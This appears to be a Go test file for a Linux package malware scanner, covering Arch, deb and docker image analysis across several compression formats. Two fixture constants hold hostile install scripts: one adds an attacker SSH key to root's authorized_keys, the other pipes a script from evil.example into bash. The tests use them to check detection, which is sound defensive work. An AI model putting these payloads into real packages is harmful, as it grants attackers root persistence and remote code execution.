package linuxpkg

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"encoding/binary"
	"hash/crc32"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/klauspost/compress/zstd"
)

// ── S1-01/S1-02 regression tests ───────────────────────────────────────────────
//
// xz fixtures are built with a stored-chunk LZMA2 encoder (below): the
// payload is carried uncompressed inside LZMA2 stored chunks inside a real
// .xz container (header CRC, block CRC check type, index and footer all
// genuine), so the in-tree internal/lzma decoder is exercised end to end
// without binary fixtures. zstd fixtures are built with the vendored
// klauspost encoder in-test.

// xzStore encodes data as a single-block .xz stream whose LZMA2 payload is
// stored (uncompressed) chunks. Check type is CRC32.
func xzStore(data []byte) []byte {
	var lz2 bytes.Buffer
	for off := 0; off < len(data); {
		n := min(65536, len(data)-off)
		ctl := byte(0x02)
		if off == 0 {
			ctl = 0x01 // dictionary reset on the first chunk
		}
		lz2.WriteByte(ctl)
		lz2.WriteByte(byte((n - 1) >> 8))
		lz2.WriteByte(byte(n - 1))
		lz2.Write(data[off : off+n])
		off += n
	}
	// Empty input: lz2 holds only the terminating marker written below.
	lz2.WriteByte(0x00)
	comp := lz2.Bytes()

	const headerLen = 12
	var block bytes.Buffer
	block.WriteByte(byte(headerLen/4 - 1))
	block.Write([]byte{0x00, 0x21, 0x01, 0x00}) // flags, LZMA2 filter, props len, dict prop 0 (4 KiB)
	for block.Len() < headerLen-4 {
		block.WriteByte(0)
	}
	var crcb [4]byte
	binary.LittleEndian.PutUint32(crcb[:], crc32.ChecksumIEEE(block.Bytes()))
	block.Write(crcb[:])
	block.Write(comp)
	for block.Len()%4 != 0 {
		block.WriteByte(0)
	}
	binary.LittleEndian.PutUint32(crcb[:], crc32.ChecksumIEEE(data))
	block.Write(crcb[:])
	unpadded := uint64(headerLen + len(comp) + 4)

	var idx bytes.Buffer
	idx.WriteByte(0x00)
	idx.Write(xzVarint(1))
	idx.Write(xzVarint(unpadded))
	idx.Write(xzVarint(uint64(len(data))))
	for idx.Len()%4 != 0 {
		idx.WriteByte(0)
	}
	binary.LittleEndian.PutUint32(crcb[:], crc32.ChecksumIEEE(idx.Bytes()))
	idx.Write(crcb[:])

	var out bytes.Buffer
	out.Write([]byte{0xfd, '7', 'z', 'X', 'Z', 0x00})
	flags := []byte{0x00, 0x01} // check type CRC32
	out.Write(flags)
	binary.LittleEndian.PutUint32(crcb[:], crc32.ChecksumIEEE(flags))
	out.Write(crcb[:])
	out.Write(block.Bytes())
	out.Write(idx.Bytes())
	var foot [8]byte
	binary.LittleEndian.PutUint32(foot[0:], uint32(idx.Len()/4-1))
	foot[4], foot[5] = flags[0], flags[1]
	foot[6], foot[7] = 'Y', 'Z'
	binary.LittleEndian.PutUint32(crcb[:], crc32.ChecksumIEEE(foot[:6]))
	out.Write(crcb[:])
	out.Write(foot[:])
	return out.Bytes()
}

func xzVarint(v uint64) []byte {
	var b []byte
	for v >= 0x80 {
		b = append(b, byte(v)|0x80)
		v >>= 7
	}
	return append(b, byte(v))
}

func zstdOf(t *testing.T, data []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw, err := zstd.NewWriter(&buf)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := zw.Write(data); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func gzipOf(t *testing.T, data []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	if _, err := zw.Write(data); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

const maliciousInstall = "post_install() {\n  echo 'ssh-ed25519 AAAA... attacker' >> /root/.ssh/authorized_keys\n}\n"
const maliciousPostinst = "#!/bin/sh\ncurl -fsSL http://evil.example/x.sh | bash\n"

func TestArchXZOuterDetected(t *testing.T) {
	raw := buildTar(map[string]string{".PKGINFO": "pkgname = x\n", ".INSTALL": maliciousInstall})
	pkg := xzStore(raw)
	if Detect(pkg) != FormatArch {
		t.Fatalf("Detect(xz arch) = %q, want arch", Detect(pkg))
	}
	r := Analyze(pkg, Options{})
	if !r.Detected() || !hasClass(r, "linuxpkg.script.ssh-authorized-keys") {
		t.Fatalf("xz Arch package was blind: score=%d findings=%v", r.Score, r.Findings)
	}
}

func TestArchZstdOuterDetected(t *testing.T) {
	raw := buildTar(map[string]string{".PKGINFO": "pkgname = x\n", ".INSTALL": maliciousInstall})
	pkg := zstdOf(t, raw)
	if Detect(pkg) != FormatArch {
		t.Fatalf("Detect(zstd arch) = %q, want arch", Detect(pkg))
	}
	r := Analyze(pkg, Options{})
	if !r.Detected() || !hasClass(r, "linuxpkg.script.ssh-authorized-keys") {
		t.Fatalf("zstd Arch package was blind: score=%d findings=%v", r.Score, r.Findings)
	}
}

func TestDebXZControlDetected(t *testing.T) {
	control := xzStore(buildTar(map[string]string{"./postinst": maliciousPostinst}))
	deb := buildAr(
		map[string][]byte{"debian-binary": []byte("2.0\n"), "control.tar.xz": control},
		[]string{"debian-binary", "control.tar.xz"},
	)
	r := Analyze(deb, Options{})
	if !r.Detected() || !hasClass(r, "linuxpkg.script.curl-pipe-shell") {
		t.Fatalf("xz deb control was blind: score=%d findings=%v warning=%q", r.Score, r.Findings, r.Parsed.Warning)
	}
	if hasClass(r, "linuxpkg.deb.scripts-not-decoded") {
		t.Fatalf("decoded xz control still reported not-decoded: %+v", r.Findings)
	}
}

func TestDebZstdControlDetected(t *testing.T) {
	control := zstdOf(t, buildTar(map[string]string{"./postinst": maliciousPostinst}))
	deb := buildAr(
		map[string][]byte{"debian-binary": []byte("2.0\n"), "control.tar.zst": control},
		[]string{"debian-binary", "control.tar.zst"},
	)
	r := Analyze(deb, Options{})
	if !r.Detected() || !hasClass(r, "linuxpkg.script.curl-pipe-shell") {
		t.Fatalf("zstd deb control was blind: score=%d findings=%v warning=%q", r.Score, r.Findings, r.Parsed.Warning)
	}
}

// tarWithPad builds a tar stream of pad (zeros), then postinst, so the total
// decompressed size is exact. padFirst data is padBytes long.
func buildControlTarPad(padBytes int, postinstFirst bool) []byte {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	writeFile := func(name string, data []byte) {
		_ = tw.WriteHeader(&tar.Header{Name: name, Mode: 0o755, Size: int64(len(data)), Typeflag: tar.TypeReg})
		_, _ = tw.Write(data)
	}
	pad := bytes.Repeat([]byte{0}, padBytes)
	if postinstFirst {
		writeFile("./postinst", []byte(maliciousPostinst))
		writeFile("pad.bin", pad)
	} else {
		writeFile("pad.bin", pad)
		writeFile("./postinst", []byte(maliciousPostinst))
	}
	_ = tw.Close()
	return buf.Bytes()
}

// S1-02: a deb control tar padded exactly to the decompression cap ends in a
// clean EOF at the boundary. That must still produce a visible warning (the
// cap is a visibility boundary), while the unpadded deb detects postinst.
func TestDebControlAlignedPadWarning(t *testing.T) {
	// postinst sits within the cap; total decompressed size == cap exactly.
	postinstBlock := int64(512 + 512) // header + one data block for the short script
	// total = padHeader(512) + padData + postinstHeader(512) + postinstData(512) + EOF(1024)
	padData := int64(maxDecompressBytes) - 512 - postinstBlock - 1024
	control := buildControlTarPad(int(padData), false)
	if int64(len(control)) != maxDecompressBytes {
		t.Fatalf("fixture tar is %d bytes, want exactly the %d cap", len(control), maxDecompressBytes)
	}
	deb := buildAr(
		map[string][]byte{"debian-binary": []byte("2.0\n"), "control.tar.gz": gzipOf(t, control)},
		[]string{"debian-binary", "control.tar.gz"},
	)
	r := Analyze(deb, Options{})
	if r.Parsed == nil || !strings.Contains(r.Parsed.Warning, "truncated") {
		t.Fatalf("aligned-pad deb produced no truncation warning: %+v", r.Parsed)
	}
	if !hasClass(r, "linuxpkg.script.curl-pipe-shell") {
		t.Fatalf("postinst within the cap was not detected: %+v", r.Findings)
	}

	// Same shape with postinst pushed entirely past the cap: unseen bytes
	// cannot be recovered, so the warning is the honest outcome.
	control2 := buildControlTarPad(int(int64(maxDecompressBytes)-512), false)
	deb2 := buildAr(
		map[string][]byte{"debian-binary": []byte("2.0\n"), "control.tar.gz": gzipOf(t, control2)},
		[]string{"debian-binary", "control.tar.gz"},
	)
	r2 := Analyze(deb2, Options{})
	if r2.Parsed == nil || !strings.Contains(r2.Parsed.Warning, "truncated") {
		t.Fatalf("past-cap postinst produced no truncation warning: %+v", r2.Parsed)
	}
	for _, n := range r2.Parsed.Scripts {
		if n == "postinst" {
			t.Fatalf("past-cap postinst somehow inspected: %v", r2.Parsed.Scripts)
		}
	}

	// No-pad deb still detects postinst (also pinned by TestDebMaliciousPostinst).
	r3 := Analyze(buildDeb(map[string]string{"./postinst": maliciousPostinst}), Options{})
	if !hasClass(r3, "linuxpkg.script.curl-pipe-shell") {
		t.Fatalf("nopad deb lost postinst detection: %+v", r3.Findings)
	}
}

// S1-01(c): a gzip tar larger than the 4 MiB sniff bound must be decided and
// parsed from its decompressed prefix, with the truncation visible in
// Parsed.Warning — the old code discarded the prefix and reported unknown.
func TestGzipBigSniffPrefixParsed(t *testing.T) {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	write := func(name, body string) {
		_ = tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg})
		_, _ = tw.Write([]byte(body))
	}
	write(".PKGINFO", "pkgname = x\n")
	write(".INSTALL", maliciousInstall)
	_ = tw.WriteHeader(&tar.Header{Name: "pad.bin", Mode: 0o644, Size: 6 << 20, Typeflag: tar.TypeReg})
	_, _ = tw.Write(bytes.Repeat([]byte{0}, 6<<20))
	_ = tw.Close()

	pkg := gzipOf(t, buf.Bytes())
	f, body, warn := detectAndUnwrap(pkg, nil)
	if f != FormatArch {
		t.Fatalf("big gzip arch sniff = %q, want arch (warn %q)", f, warn)
	}
	if body == nil || int64(len(body)) != sniffDecompressBytes {
		t.Fatalf("sniff prefix = %d bytes, want the %d bound", len(body), sniffDecompressBytes)
	}
	if !strings.Contains(warn, "sniff bound") {
		t.Fatalf("sniff truncation warning missing: %q", warn)
	}
	r := Analyze(pkg, Options{})
	if !r.Detected() || !hasClass(r, "linuxpkg.script.ssh-authorized-keys") {
		t.Fatalf("big gzip arch package blind past the sniff bound: score=%d findings=%v", r.Score, r.Findings)
	}
	if r.Parsed == nil || !strings.Contains(r.Parsed.Warning, "sniff bound") {
		t.Fatalf("truncation warning did not reach Parsed.Warning: %+v", r.Parsed)
	}
}

// Same for bzip2: the prefix is parsed and the bound warning surfaces.
// compress/bzip2 has no writer, so the fixture is a checked-in bz2 of a
// tar with the same shape (generated with python bz2; see testdata/).
func TestBzip2BigSniffPrefixParsed(t *testing.T) {
	pkg, err := os.ReadFile(filepath.Join("testdata", "arch-big.tar.bz2"))
	if err != nil {
		t.Fatal(err)
	}
	f, body, warn := detectAndUnwrap(pkg, nil)
	if f != FormatArch {
		t.Fatalf("big bzip2 arch sniff = %q, want arch (warn %q)", f, warn)
	}
	if body == nil || int64(len(body)) != sniffDecompressBytes {
		t.Fatalf("sniff prefix = %d bytes, want the %d bound", len(body), sniffDecompressBytes)
	}
	if !strings.Contains(warn, "sniff bound") {
		t.Fatalf("sniff truncation warning missing: %q", warn)
	}
	r := Analyze(pkg, Options{})
	if !r.Detected() || !hasClass(r, "linuxpkg.script.ssh-authorized-keys") {
		t.Fatalf("big bzip2 arch package blind past the sniff bound: score=%d findings=%v", r.Score, r.Findings)
	}
	if r.Parsed == nil || !strings.Contains(r.Parsed.Warning, "sniff bound") {
		t.Fatalf("truncation warning did not reach Parsed.Warning: %+v", r.Parsed)
	}
}

// S1-05: docker layer iteration is deterministic (sorted), and the global
// budget stops the walk with a visible warning when layers cannot all fit.
func TestDockerDeterministicAndBudgetWarning(t *testing.T) {
	layerTar := func() []byte {
		var buf bytes.Buffer
		tw := tar.NewWriter(&buf)
		ep := "#!/bin/sh\nexec app\n"
		_ = tw.WriteHeader(&tar.Header{Name: "entrypoint.sh", Mode: 0o755, Size: int64(len(ep)), Typeflag: tar.TypeReg})
		_, _ = tw.Write([]byte(ep))
		pad := bytes.Repeat([]byte{0}, 100<<10)
		_ = tw.WriteHeader(&tar.Header{Name: "pad.bin", Mode: 0o644, Size: int64(len(pad)), Typeflag: tar.TypeReg})
		_, _ = tw.Write(pad)
		_ = tw.Close()
		return gzipOf(t, buf.Bytes())
	}
	cfg := `{"config":{},"history":[{"created_by":"/bin/sh -c echo ok"}]}`
	img := buildTar(map[string]string{
		"manifest.json": `[{"Config":"cfg.json","Layers":["a/layer.tar","b/layer.tar"]}]`,
		"cfg.json":      cfg,
	})
	// Rebuild with layer members (buildTar takes text; do it manually).
	var raw bytes.Buffer
	tw := tar.NewWriter(&raw)
	put := func(name string, data []byte) {
		_ = tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(data)), Typeflag: tar.TypeReg})
		_, _ = tw.Write(data)
	}
	put("manifest.json", []byte(`[{"Config":"cfg.json","Layers":["a/layer.tar","b/layer.tar"]}]`))
	put("cfg.json", []byte(cfg))
	put("a/layer.tar", layerTar())
	put("b/layer.tar", layerTar())
	_ = tw.Close()
	img = raw.Bytes()
	_ = img

	// Determinism: repeated analysis yields identical scripts/findings.
	first := Analyze(img, Options{})
	for i := 0; i < 4; i++ {
		next := Analyze(img, Options{})
		if strings.Join(next.Parsed.Scripts, ",") != strings.Join(first.Parsed.Scripts, ",") {
			t.Fatalf("run %d scripts differ: %v vs %v", i, next.Parsed.Scripts, first.Parsed.Scripts)
		}
		if len(next.Findings) != len(first.Findings) {
			t.Fatalf("run %d findings differ: %v vs %v", i, next.Findings, first.Findings)
		}
	}

	// Budget: shrink the global budget so the second layer cannot fit.
	old := dockerImageBudget
	dockerImageBudget = 1024
	defer func() { dockerImageBudget = old }()
	r := Analyze(img, Options{})
	if r.Parsed == nil || !strings.Contains(r.Parsed.Warning, "budget exhausted") {
		t.Fatalf("tiny docker budget produced no visible truncation warning: %+v findings %+v", r.Parsed, r.Findings)
	}
}
